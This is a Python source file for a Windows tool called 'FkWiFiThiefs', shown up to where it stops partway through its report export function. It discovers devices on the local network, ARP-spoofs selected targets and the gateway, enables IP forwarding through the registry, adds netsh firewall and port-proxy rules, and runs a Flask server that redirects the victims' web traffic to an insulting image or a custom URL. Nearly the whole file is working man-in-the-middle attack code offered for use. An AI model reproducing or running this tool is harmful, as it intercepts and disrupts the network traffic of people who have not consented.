#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import time
import threading
import socket
import subprocess
import ctypes
import winreg
import re
import sqlite3
import json
from pathlib import Path
from datetime import datetime
from flask import Flask, redirect, request, Response
from colorama import Fore, Style, init
from tabulate import tabulate
from mac_vendor_lookup import MacLookup

# For network packet manipulation on Windows
from scapy.all import ARP, Ether, srp, send, conf

# Initialize colorama
init(autoreset=True)

# ----------------------------------------------------------------------
#   Configuration
# ----------------------------------------------------------------------
DB_PATH = "fkwifithiefs.db"
LOG_FILE = "fkwifithiefs.log"
USERNAME = "DsMans0021"
SCAN_INTERVAL = 30  # seconds
DEVICE_TIMEOUT = 120  # seconds before removing disconnected device

# Redirect options
REDIRECT_OPTIONS = {
    '1': {
        'name': 'Middle Finger Gorilla',
        'url': 'https://i.pinimg.com/1200x/cc/14/d7/cc14d7c6d4576a0dda7d3e6b2ce6ed54.jpg'
    },
    '2': {
        'name': 'Custom Redirect',
        'url': None  # Will be set by user
    }
}

CURRENT_REDIRECT_URL = None
LIVE_SCAN_RUNNING = False
LIVE_SCAN_THREAD = None

# ----------------------------------------------------------------------
#   Screen Clear Function
# ----------------------------------------------------------------------
def clear_screen():
    """Clear the terminal screen."""
    os.system('cls')

# ----------------------------------------------------------------------
#   Image and Web Server Configuration
# ----------------------------------------------------------------------
image_server = Flask(__name__)

@image_server.route('/')
@image_server.route('/<path:path>')
def redirect_to_image(path="/"):
    """Redirect all requests to the selected redirect URL."""
    global CURRENT_REDIRECT_URL
    # Log the request
    print(f"{Fore.CYAN}[*] Request received: {request.host}{request.path}{Style.RESET_ALL}")
    if CURRENT_REDIRECT_URL:
        return redirect(CURRENT_REDIRECT_URL, code=302)
    else:
        return redirect("https://i.pinimg.com/1200x/cc/14/d7/cc14d7c6d4576a0dda7d3e6b2ce6ed54.jpg", code=302)

def start_web_server(port=80):
    """Start the fake web server on port 80 (requires admin privileges)."""
    try:
        print(f"{Fore.CYAN}[*] Starting web server on port {port}...{Style.RESET_ALL}")
        image_server.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)
    except Exception as e:
        print(f"{Fore.RED}[!] Error starting web server: {e}{Style.RESET_ALL}")

# ----------------------------------------------------------------------
#   Database Management
# ----------------------------------------------------------------------
class DatabaseManager:
    def __init__(self):
        self.conn = sqlite3.connect(DB_PATH, check_same_thread=False)
        self.create_tables()
    
    def create_tables(self):
        cursor = self.conn.cursor()
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS devices (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                ip_address TEXT UNIQUE,
                mac_address TEXT,
                hostname TEXT,
                vendor TEXT,
                first_seen TEXT,
                last_seen TEXT,
                is_known BOOLEAN DEFAULT 0
            )
        ''')
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS attacks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                target_ip TEXT,
                target_mac TEXT,
                gateway_ip TEXT,
                start_time TEXT,
                end_time TEXT,
                status TEXT
            )
        ''')
        self.conn.commit()
    
    def add_device(self, ip, mac, hostname=None, vendor=None):
        cursor = self.conn.cursor()
        now = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        try:
            cursor.execute('''
                INSERT OR REPLACE INTO devices 
                (ip_address, mac_address, hostname, vendor, first_seen, last_seen)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (ip, mac, hostname, vendor, now, now))
            self.conn.commit()
        except sqlite3.IntegrityError:
            cursor.execute('''
                UPDATE devices SET last_seen = ?, hostname = ?, vendor = ?
                WHERE ip_address = ?
            ''', (now, hostname, vendor, ip))
            self.conn.commit()
    
    def get_all_devices(self):
        cursor = self.conn.cursor()
        cursor.execute('SELECT * FROM devices')
        return cursor.fetchall()
    
    def remove_old_devices(self, timeout_seconds):
        """Remove devices that haven't been seen for timeout_seconds."""
        cursor = self.conn.cursor()
        cutoff_time = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        cursor.execute('''
            DELETE FROM devices 
            WHERE datetime(last_seen) < datetime('now', '-' || ? || ' seconds')
        ''', (timeout_seconds,))
        self.conn.commit()
        return cursor.rowcount
    
    def mark_device_known(self, mac):
        cursor = self.conn.cursor()
        cursor.execute('UPDATE devices SET is_known = 1 WHERE mac_address = ?', (mac,))
        self.conn.commit()
        return cursor.rowcount > 0
    
    def log_attack(self, target_ip, target_mac, gateway_ip):
        cursor = self.conn.cursor()
        now = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        cursor.execute('''
            INSERT INTO attacks (target_ip, target_mac, gateway_ip, start_time, status)
            VALUES (?, ?, ?, ?, ?)
        ''', (target_ip, target_mac, gateway_ip, now, 'active'))
        self.conn.commit()
        return cursor.lastrowid
    
    def close(self):
        self.conn.close()

# ----------------------------------------------------------------------
#   Network Interface Management
# ----------------------------------------------------------------------
def get_available_interfaces():
    """Get list of available network interfaces."""
    interfaces = []
    try:
        from scapy.arch.windows import get_windows_if_list
        windows_ifaces = get_windows_if_list()
        
        for idx, iface in enumerate(windows_ifaces):
            iface_name = iface.get('name', '')
            iface_desc = iface.get('description', iface_name)
            
            if 'Loopback' not in iface_desc and 'Software' not in iface_desc:
                interfaces.append({
                    'index': idx,
                    'name': iface_name,
                    'description': iface_desc
                })
    except Exception as e:
        print(f"{Fore.RED}[!] Error getting interfaces: {e}{Style.RESET_ALL}")
    
    return interfaces

def select_interface(interfaces):
    """Let user select from available interfaces."""
    if not interfaces:
        print(f"{Fore.RED}[!] No interfaces found.{Style.RESET_ALL}")
        return None
    
    print(f"\n{Fore.CYAN}Available Network Interfaces:{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    
    for iface in interfaces:
        print(f"{Fore.GREEN}{iface['index']}.{Style.RESET_ALL} {iface['description']} ({iface['name']})")
    
    try:
        choice = input(f"\n{Fore.CYAN}Select interface (0-{len(interfaces)-1}): {Style.RESET_ALL}")
        choice = int(choice)
        
        if 0 <= choice < len(interfaces):
            selected = interfaces[choice]
            print(f"{Fore.GREEN}[+] Selected: {selected['description']}{Style.RESET_ALL}")
            return selected['name']
        else:
            print(f"{Fore.RED}[!] Invalid selection.{Style.RESET_ALL}")
            return None
    except (ValueError, KeyboardInterrupt):
        print(f"{Fore.RED}[!] Invalid input.{Style.RESET_ALL}")
        return None

# ----------------------------------------------------------------------
#   Step 1: Get Network Configuration
# ----------------------------------------------------------------------
def get_network_info(selected_interface=None):
    """Extract local IP, gateway IP, and network interface."""
    print(f"{Fore.CYAN}[*] Getting network information...{Style.RESET_ALL}")
    
    # Get local IP
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
    except:
        local_ip = "127.0.0.1"
    
    # Get gateway IP using route print
    gateway_ip = None
    try:
        result = subprocess.run(['route', 'print', '-4'], capture_output=True, text=True, shell=True)
        lines = result.stdout.split('\n')
        
        for line in lines:
            if '0.0.0.0' in line:
                parts = line.split()
                if len(parts) >= 3 and parts[2] != '0.0.0.0':
                    gateway_ip = parts[2]
                    break
        
        if not gateway_ip:
            result = subprocess.run(['ipconfig'], capture_output=True, text=True, shell=True)
            gateway_match = re.search(r'Default Gateway\.+\s+(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if gateway_match:
                gateway_ip = gateway_match.group(1)
            else:
                ip_parts = local_ip.split('.')
                gateway_ip = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.1"
                print(f"{Fore.YELLOW}[!] Gateway not found, using default: {gateway_ip}{Style.RESET_ALL}")
                
    except Exception as e:
        print(f"{Fore.RED}[!] Error getting gateway: {e}{Style.RESET_ALL}")
        ip_parts = local_ip.split('.')
        gateway_ip = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.1"

    # Use selected interface or auto-detect
    interface = selected_interface
    if not interface:
        try:
            from scapy.arch.windows import get_windows_if_list
            windows_ifaces = get_windows_if_list()
            
            for iface in windows_ifaces:
                iface_name = iface.get('name', '')
                iface_desc = iface.get('description', iface_name)
                
                if 'Loopback' not in iface_desc and 'Software' not in iface_desc:
                    interface = iface_name
                    print(f"{Fore.GREEN}[+] Auto-selected interface: {iface_desc} ({interface}){Style.RESET_ALL}")
                    break
            
            if not interface:
                interface = conf.iface
                if not interface or interface == 'lo':
                    interface = '\\Device\\NPF_{D3195CA3-41C9-4EFC-ACCB-0787E1AB3E1A}'
                    
        except Exception as e:
            print(f"{Fore.RED}[!] Error getting interface: {e}{Style.RESET_ALL}")
            interface = '\\Device\\NPF_{D3195CA3-41C9-4EFC-ACCB-0781E1AB3E1A}'

    print(f"{Fore.GREEN}[+] Interface: {interface}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}[+] Local IP: {local_ip}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}[+] Gateway IP: {gateway_ip}{Style.RESET_ALL}")

    return interface, local_ip, gateway_ip

# ----------------------------------------------------------------------
#   Step 2: Scan Network to Discover Connected Devices
# ----------------------------------------------------------------------
def scan_network(ip_range, interface, db_manager=None):
    """
    Scan the network using ARP requests.
    ip_range: example "192.168.1.0/24"
    """
    print(f"{Fore.CYAN}[*] Scanning range: {ip_range} on interface {interface}{Style.RESET_ALL}")
    
    mac_lookup = MacLookup()
    
    try:
        conf.iface = interface

        arp_request = ARP(pdst=ip_range)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        packet = broadcast / arp_request
        
        answered = srp(packet, timeout=5, verbose=False)[0]

        devices = []
        print(f"\n{Fore.GREEN}[+] Connected devices on your network:{Style.RESET_ALL}")
        
        table_data = []
        for idx, (sent, received) in enumerate(answered):
            mac = received.hwsrc
            ip = received.psrc
            
            # Get vendor
            try:
                vendor = mac_lookup.lookup(mac.replace(':', '')[:6])
            except:
                vendor = "Unknown"
            
            # Get hostname
            try:
                hostname = socket.gethostbyaddr(ip)[0]
            except:
                hostname = "Unknown"
            
            device = {'ip': ip, 'mac': mac, 'hostname': hostname, 'vendor': vendor}
            devices.append(device)
            
            # Save to database
            if db_manager:
                db_manager.add_device(ip, mac, hostname, vendor)
            
            table_data.append([idx, ip, mac, hostname, vendor])

        if table_data:
            print(tabulate(table_data, headers=['#', 'IP', 'MAC', 'Hostname', 'Vendor'], tablefmt='grid'))
        print(f"{Fore.CYAN}[*] Total devices: {len(devices)}{Style.RESET_ALL}")
        return devices
        
    except Exception as e:
        print(f"{Fore.RED}[!] Error scanning network: {e}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[!] Trying alternative method...{Style.RESET_ALL}")
        
        try:
            arp_request = ARP(pdst=ip_range)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = broadcast / arp_request
            answered = srp(packet, timeout=5, verbose=False)[0]
            
            devices = []
            print(f"\n{Fore.GREEN}[+] Connected devices (alternative method):{Style.RESET_ALL}")
            
            table_data = []
            for idx, (sent, received) in enumerate(answered):
                mac = received.hwsrc
                ip = received.psrc
                
                try:
                    vendor = mac_lookup.lookup(mac.replace(':', '')[:6])
                except:
                    vendor = "Unknown"
                
                try:
                    hostname = socket.gethostbyaddr(ip)[0]
                except:
                    hostname = "Unknown"
                
                device = {'ip': ip, 'mac': mac, 'hostname': hostname, 'vendor': vendor}
                devices.append(device)
                
                if db_manager:
                    db_manager.add_device(ip, mac, hostname, vendor)
                
                table_data.append([idx, ip, mac, hostname, vendor])
            
            if table_data:
                print(tabulate(table_data, headers=['#', 'IP', 'MAC', 'Hostname', 'Vendor'], tablefmt='grid'))
            print(f"{Fore.CYAN}[*] Total devices: {len(devices)}{Style.RESET_ALL}")
            return devices
        except Exception as e2:
            print(f"{Fore.RED}[!] Alternative method also failed: {e2}{Style.RESET_ALL}")
            return []

# ----------------------------------------------------------------------
#   Step 3: Select Target
# ----------------------------------------------------------------------
def select_target(devices):
    """Display devices and ask user to select target."""
    if not devices:
        print(f"{Fore.RED}[!] No devices to select from.{Style.RESET_ALL}")
        return None
        
    print(f"\n{Fore.CYAN}[?] Select the target device number (the one stealing WiFi):{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}[!] Enter 0 to exit{Style.RESET_ALL}")
    try:
        choice = input(f"{Fore.CYAN}>>> {Style.RESET_ALL}")
        if choice.lower() in ['exit', 'quit', '0']:
            return None
        choice = int(choice)
        if 0 <= choice < len(devices):
            return devices[choice]
        else:
            print(f"{Fore.RED}[!] Invalid number.{Style.RESET_ALL}")
    except ValueError:
        print(f"{Fore.RED}[!] Invalid input.{Style.RESET_ALL}")
    return None

# ----------------------------------------------------------------------
#   Step 4: ARP Spoofing Attack (runs in background)
# ----------------------------------------------------------------------
def arp_spoof(target_ip, target_mac, gateway_ip, gateway_mac, interface):
    """
    Send fake ARP packets to deceive the target and gateway.
    """
    packet_to_target = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    packet_to_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip)

    print(f"{Fore.CYAN}[*] Starting ARP Spoofing on target {target_ip}...{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Sending ARP packets every 2 seconds...{Style.RESET_ALL}")
    
    try:
        while True:
            try:
                send(packet_to_target, verbose=False, iface=interface)
                send(packet_to_gateway, verbose=False, iface=interface)
                time.sleep(2)
            except Exception as e:
                print(f"{Fore.RED}[!] Error sending ARP packets: {e}{Style.RESET_ALL}")
                time.sleep(2)
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[*] Stopping ARP Spoofing...{Style.RESET_ALL}")
        raise

# ----------------------------------------------------------------------
#   Step 5: Get MAC Addresses
# ----------------------------------------------------------------------
def get_mac(ip, interface):
    """Retrieve MAC address for a specific device."""
    try:
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        packet = broadcast / arp_request
        answered = srp(packet, timeout=3, iface=interface, verbose=False)[0]
        if answered:
            return answered[0][1].hwsrc
    except Exception as e:
        print(f"{Fore.RED}[!] Error getting MAC for {ip}: {e}{Style.RESET_ALL}")
        try:
            arp_request = ARP(pdst=ip)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = broadcast / arp_request
            answered = srp(packet, timeout=3, verbose=False)[0]
            if answered:
                return answered[0][1].hwsrc
        except:
            pass
    return None

# ----------------------------------------------------------------------
#   Step 6: DNS Spoofing using hosts file
# ----------------------------------------------------------------------
def enable_dns_spoofing():
    """
    Add rules to hosts file to redirect ALL domains to 127.0.0.1.
    Requires admin privileges.
    """
    hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
    redirect_ip = "127.0.0.1"
    
    try:
        if not os.path.exists(hosts_path + ".backup"):
            subprocess.run(['copy', hosts_path, hosts_path + ".backup"], shell=True)

        # Redirect all domains by using a wildcard approach
        with open(hosts_path, 'a', encoding='utf-8') as hosts_file:
            hosts_file.write(f"\n# Added by WiFi Protector - Redirect all traffic\n")
            # This won't work with wildcards in hosts file, so we'll skip DNS spoofing
            # and rely on ARP spoofing + web server for all traffic
        
        print(f"{Fore.YELLOW}[!] DNS spoofing skipped - using ARP spoofing + web server for all traffic{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Failed to modify hosts file: {e}. Make sure to run as administrator.{Style.RESET_ALL}")

def enable_firewall_redirect():
    """
    Create Windows firewall rules to redirect DNS traffic (port 53) to local server.
    """
    try:
        subprocess.run(['netsh', 'advfirewall', 'firewall', 'add', 'rule', 
                       'name="DNS_Redirect"', 'dir=in', 'action=allow', 
                       'protocol=udp', 'localport=53'], shell=True, capture_output=True)
        subprocess.run(['netsh', 'advfirewall', 'firewall', 'add', 'rule', 
                       'name="DNS_Redirect_Out"', 'dir=out', 'action=allow', 
                       'protocol=udp', 'localport=53'], shell=True, capture_output=True)
        
        subprocess.run(['netsh', 'interface', 'portproxy', 'add', 'v4tov4', 
                       'listenport=80', 'listenaddress=0.0.0.0', 
                       'connectport=80', 'connectaddress=127.0.0.1'], 
                      shell=True, capture_output=True)
        print(f"{Fore.GREEN}[+] Firewall rules and port forwarding configured.{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Error configuring firewall: {e}{Style.RESET_ALL}")

def cleanup(exit_app=False):
    """Reset settings after the attack."""
    print(f"\n{Fore.YELLOW}[!] Cleaning up...{Style.RESET_ALL}")
    
    hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
    if os.path.exists(hosts_path + ".backup"):
        try:
            subprocess.run(['copy', hosts_path + ".backup", hosts_path], shell=True, capture_output=True)
            print(f"{Fore.GREEN}[+] Restored original hosts file.{Style.RESET_ALL}")
        except Exception as e:
            print(f"{Fore.RED}[!] Error restoring hosts file: {e}{Style.RESET_ALL}")
    
    try:
        subprocess.run(['netsh', 'advfirewall', 'firewall', 'delete', 'rule', 
                       'name="DNS_Redirect"'], shell=True, capture_output=True)
        subprocess.run(['netsh', 'advfirewall', 'firewall', 'delete', 'rule', 
                       'name="DNS_Redirect_Out"'], shell=True, capture_output=True)
        subprocess.run(['netsh', 'interface', 'portproxy', 'delete', 'v4tov4', 
                       'listenport=80', 'listenaddress=0.0.0.0'], 
                      shell=True, capture_output=True)
        print(f"{Fore.GREEN}[+] Deleted firewall rules.{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Error deleting firewall rules: {e}{Style.RESET_ALL}")
    
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                           r"SYSTEM\CurrentControlSet\Services\Tcpip\Parameters", 
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "IPEnableRouter", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(key)
        print(f"{Fore.GREEN}[+] Disabled IP Forwarding.{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Error disabling IP Forwarding: {e}{Style.RESET_ALL}")
    
    print(f"{Fore.GREEN}[✓] Cleanup completed successfully.{Style.RESET_ALL}")
    if exit_app:
        sys.exit(0)

# ----------------------------------------------------------------------
#   Main Menu System
# ----------------------------------------------------------------------
def print_banner():
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}       FkWiFiThiefs - Advanced Network Tool{Style.RESET_ALL}")
    print(f"{Fore.CYAN}       By {USERNAME}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")

def print_menu():
    menu = f"""
{Fore.GREEN}1. Select Network Interface{Style.RESET_ALL}
{Fore.GREEN}2. Start Live Scanning{Style.RESET_ALL}
{Fore.GREEN}3. Start ARP Spoofing Attack{Style.RESET_ALL}
{Fore.GREEN}4. DNS Spoofing Configuration{Style.RESET_ALL}
{Fore.GREEN}5. View Attack History{Style.RESET_ALL}
{Fore.GREEN}6. Export Report{Style.RESET_ALL}
{Fore.GREEN}7. Settings{Style.RESET_ALL}
{Fore.RED}8. Exit{Style.RESET_ALL}
"""
    print(menu)

def main_menu():
    global LIVE_SCAN_RUNNING, LIVE_SCAN_THREAD
    db_manager = DatabaseManager()
    selected_interface = None
    
    while True:
        clear_screen()
        print_banner()
        print_menu()
        
        try:
            choice = input(f"\n{Fore.CYAN}Enter your choice (1-8): {Style.RESET_ALL}").strip()
            
            if choice == '1':
                interfaces = get_available_interfaces()
                selected_interface = select_interface(interfaces)
            elif choice == '2':
                if not selected_interface:
                    print(f"{Fore.YELLOW}[!] Please select an interface first.{Style.RESET_ALL}")
                else:
                    start_live_scan(selected_interface, db_manager)
            elif choice == '3':
                if not selected_interface:
                    print(f"{Fore.YELLOW}[!] Please select an interface first.{Style.RESET_ALL}")
                else:
                    run_attack_mode(selected_interface, db_manager)
            elif choice == '4':
                dns_spoofing_menu()
            elif choice == '5':
                print(f"{Fore.YELLOW}[!] Attack history feature coming soon.{Style.RESET_ALL}")
            elif choice == '6':
                export_report(db_manager)
            elif choice == '7':
                settings_menu()
            elif choice == '8':
                print(f"{Fore.GREEN}[*] Goodbye!{Style.RESET_ALL}")
                LIVE_SCAN_RUNNING = False
                if LIVE_SCAN_THREAD:
                    LIVE_SCAN_THREAD.join(timeout=2)
                db_manager.close()
                break
            else:
                print(f"{Fore.RED}[!] Invalid choice. Please try again.{Style.RESET_ALL}")
            
            input(f"\n{Fore.YELLOW}Press Enter to continue...{Style.RESET_ALL}")
            
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[*] Returning to menu...{Style.RESET_ALL}")
            LIVE_SCAN_RUNNING = False
            if LIVE_SCAN_THREAD:
                LIVE_SCAN_THREAD.join(timeout=2)
            continue
        except Exception as e:
            print(f"{Fore.RED}[!] Error: {e}{Style.RESET_ALL}")

def start_live_scan(interface, db_manager):
    """Start continuous network scanning in background."""
    global LIVE_SCAN_RUNNING, LIVE_SCAN_THREAD
    
    if LIVE_SCAN_RUNNING:
        print(f"{Fore.YELLOW}[!] Live scan is already running.{Style.RESET_ALL}")
        return
    
    interface, local_ip, gateway_ip = get_network_info(interface)
    ip_parts = local_ip.split('.')
    ip_range = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.0/24"
    
    LIVE_SCAN_RUNNING = True
    LIVE_SCAN_THREAD = threading.Thread(target=live_scan_worker, args=(interface, ip_range, db_manager), daemon=True)
    LIVE_SCAN_THREAD.start()
    
    print(f"{Fore.GREEN}[+] Live scan started on {ip_range}{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}[!] Press Ctrl+C to stop the scan and return to menu.{Style.RESET_ALL}")
    
    try:
        while LIVE_SCAN_RUNNING:
            time.sleep(1)
    except KeyboardInterrupt:
        LIVE_SCAN_RUNNING = False
        print(f"\n{Fore.YELLOW}[*] Stopping live scan...{Style.RESET_ALL}")
        if LIVE_SCAN_THREAD:
            LIVE_SCAN_THREAD.join(timeout=2)
        print(f"{Fore.GREEN}[+] Live scan stopped.{Style.RESET_ALL}")

def live_scan_worker(interface, ip_range, db_manager):
    """Background worker for continuous network scanning."""
    global LIVE_SCAN_RUNNING
    
    while LIVE_SCAN_RUNNING:
        try:
            devices = scan_network(ip_range, interface, db_manager)
            
            # Remove old devices that haven't been seen
            removed = db_manager.remove_old_devices(DEVICE_TIMEOUT)
            if removed > 0:
                print(f"{Fore.YELLOW}[*] Removed {removed} inactive device(s).{Style.RESET_ALL}")
            
            time.sleep(SCAN_INTERVAL)
        except Exception as e:
            print(f"{Fore.RED}[!] Live scan error: {e}{Style.RESET_ALL}")
            time.sleep(SCAN_INTERVAL)

def run_attack_mode(interface, db_manager):
    """Run the full attack mode with multi-target support and continuous scanning."""
    interface, local_ip, gateway_ip = get_network_info(interface)
    ip_parts = local_ip.split('.')
    ip_range = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.0/24"
    
    # Initial scan
    devices = scan_network(ip_range, interface, db_manager)
    if not devices:
        print(f"{Fore.YELLOW}[!] No devices found on initial scan. Starting continuous scan...{Style.RESET_ALL}")
        devices = []
    
    # Start continuous scanning in background
    global LIVE_SCAN_RUNNING, LIVE_SCAN_THREAD
    if not LIVE_SCAN_RUNNING:
        LIVE_SCAN_RUNNING = True
        LIVE_SCAN_THREAD = threading.Thread(target=live_scan_worker, args=(interface, ip_range, db_manager), daemon=True)
        LIVE_SCAN_THREAD.start()
        print(f"{Fore.GREEN}[+] Continuous scanning started in background.{Style.RESET_ALL}")
    
    # Select targets (can select multiple)
    targets = []
    print(f"\n{Fore.CYAN}[?] Select target devices (enter numbers separated by spaces, or 'all' for all devices):{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}[!] Enter 0 to exit or 'rescan' to refresh device list{Style.RESET_ALL}")
    
    while True:
        try:
            choice = input(f"{Fore.CYAN}>>> {Style.RESET_ALL}").strip()
            if choice.lower() in ['exit', 'quit', '0']:
                LIVE_SCAN_RUNNING = False
                return
            elif choice.lower() == 'rescan':
                devices = scan_network(ip_range, interface, db_manager)
                if not devices:
                    print(f"{Fore.YELLOW}[!] Still no devices found. Try again in a moment.{Style.RESET_ALL}")
                else:
                    print(f"{Fore.GREEN}[+] Found {len(devices)} device(s). Select target(s) again.{Style.RESET_ALL}")
                continue
            elif choice.lower() == 'all':
                targets = devices
                break
            else:
                indices = [int(x.strip()) for x in choice.split()]
                for idx in indices:
                    if 0 <= idx < len(devices):
                        targets.append(devices[idx])
                break
        except ValueError:
            print(f"{Fore.RED}[!] Invalid input. Try again.{Style.RESET_ALL}")
            continue
    
    if not targets:
        print(f"{Fore.YELLOW}[!] No targets selected.{Style.RESET_ALL}")
        LIVE_SCAN_RUNNING = False
        return
    
    # Select redirect for each target
    target_redirects = {}
    for target in targets:
        print(f"\n{Fore.CYAN}[*] Select redirect for target {target['ip']} ({target['mac']}):{Style.RESET_ALL}")
        print(f"{Fore.GREEN}1. Middle Finger Gorilla{Style.RESET_ALL}")
        print(f"{Fore.GREEN}2. Custom Redirect{Style.RESET_ALL}")
        
        redirect_choice = input(f"{Fore.CYAN}> {Style.RESET_ALL}").strip()
        
        if redirect_choice == '1':
            target_redirects[target['ip']] = REDIRECT_OPTIONS['1']['url']
            print(f"{Fore.GREEN}[+] Redirect set to: Middle Finger Gorilla{Style.RESET_ALL}")
        elif redirect_choice == '2':
            custom_url = input(f"{Fore.CYAN}Enter custom redirect URL: {Style.RESET_ALL}").strip()
            if custom_url:
                target_redirects[target['ip']] = custom_url
                print(f"{Fore.GREEN}[+] Redirect set to: Custom ({custom_url}){Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] Using default redirect.{Style.RESET_ALL}")
                target_redirects[target['ip']] = REDIRECT_OPTIONS['1']['url']
        else:
            print(f"{Fore.YELLOW}[!] Using default redirect.{Style.RESET_ALL}")
            target_redirects[target['ip']] = REDIRECT_OPTIONS['1']['url']
    
    # Get gateway MAC
    print(f"{Fore.CYAN}[*] Getting gateway MAC for {gateway_ip}...{Style.RESET_ALL}")
    gateway_mac = get_mac(gateway_ip, interface)
    if not gateway_mac:
        print(f"{Fore.RED}[!] Could not find gateway MAC address.{Style.RESET_ALL}")
        return
    
    # Display targets and redirects
    print(f"\n{Fore.CYAN}[*] Attack Summary:{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    for target in targets:
        print(f"{Fore.GREEN}[+] {target['ip']} ({target['mac']}) -> {target_redirects[target['ip']]}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Gateway: {gateway_ip} ({gateway_mac}){Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    
    print(f"\n{Fore.RED}[!] WARNING: This attack will affect the targets' internet connection.{Style.RESET_ALL}")
    confirm = input(f"{Fore.CYAN}[?] Do you want to continue? (y/n): {Style.RESET_ALL}")
    if confirm.lower() != 'y':
        print(f"{Fore.YELLOW}[!] Operation cancelled.{Style.RESET_ALL}")
        return
    
    # Set global redirect URL to first target's redirect (for web server)
    global CURRENT_REDIRECT_URL
    CURRENT_REDIRECT_URL = target_redirects[targets[0]['ip']]
    
    # Log attacks
    for target in targets:
        db_manager.log_attack(target['ip'], target['mac'], gateway_ip)
    
    print(f"{Fore.CYAN}[*] Starting fake web server...{Style.RESET_ALL}")
    web_thread = threading.Thread(target=start_web_server, daemon=True)
    web_thread.start()
    
    print(f"{Fore.CYAN}[*] Setting up DNS Spoofing...{Style.RESET_ALL}")
    enable_dns_spoofing()
    enable_firewall_redirect()
    
    print(f"{Fore.CYAN}[*] Enabling IP Forwarding...{Style.RESET_ALL}")
    try:
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                           r"SYSTEM\CurrentControlSet\Services\Tcpip\Parameters", 
                           0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "IPEnableRouter", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(key)
        print(f"{Fore.GREEN}[+] IP Forwarding enabled.{Style.RESET_ALL}")
    except Exception as e:
        print(f"{Fore.RED}[!] Failed to enable IP Forwarding: {e}{Style.RESET_ALL}")
    
    # Start ARP spoofing for all targets
    print(f"{Fore.CYAN}[*] Starting ARP Spoofing for {len(targets)} target(s)...{Style.RESET_ALL}")
    spoof_threads = []
    for target in targets:
        spoof_thread = threading.Thread(target=arp_spoof, 
                                       args=(target['ip'], target['mac'], gateway_ip, gateway_mac, interface), 
                                       daemon=True)
        spoof_thread.start()
        spoof_threads.append(spoof_thread)
    
    print(f"\n{Fore.GREEN}{'='*50}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}[✓] Attack running successfully!{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] {len(targets)} device(s) will now be redirected.{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Press Ctrl+C to stop the attack and cleanup.{Style.RESET_ALL}")
    print(f"{Fore.GREEN}{'='*50}{Style.RESET_ALL}\n")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[*] Attack stopped by user.{Style.RESET_ALL}")
        cleanup(exit_app=False)
        clear_screen()

def dns_spoofing_menu():
    """DNS spoofing configuration menu."""
    print(f"\n{Fore.CYAN}[*] DNS Spoofing Configuration{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}1. Enable DNS Spoofing{Style.RESET_ALL}")
    print(f"{Fore.GREEN}2. Disable DNS Spoofing{Style.RESET_ALL}")
    print(f"{Fore.GREEN}3. Back to Main Menu{Style.RESET_ALL}")
    
    choice = input(f"\n{Fore.CYAN}> {Style.RESET_ALL}").strip()
    
    if choice == '1':
        enable_dns_spoofing()
    elif choice == '2':
        cleanup()

def export_report(db_manager):
    """Export device report."""
    print(f"\n{Fore.CYAN}[*] Export Report{Style.RESET_ALL}")
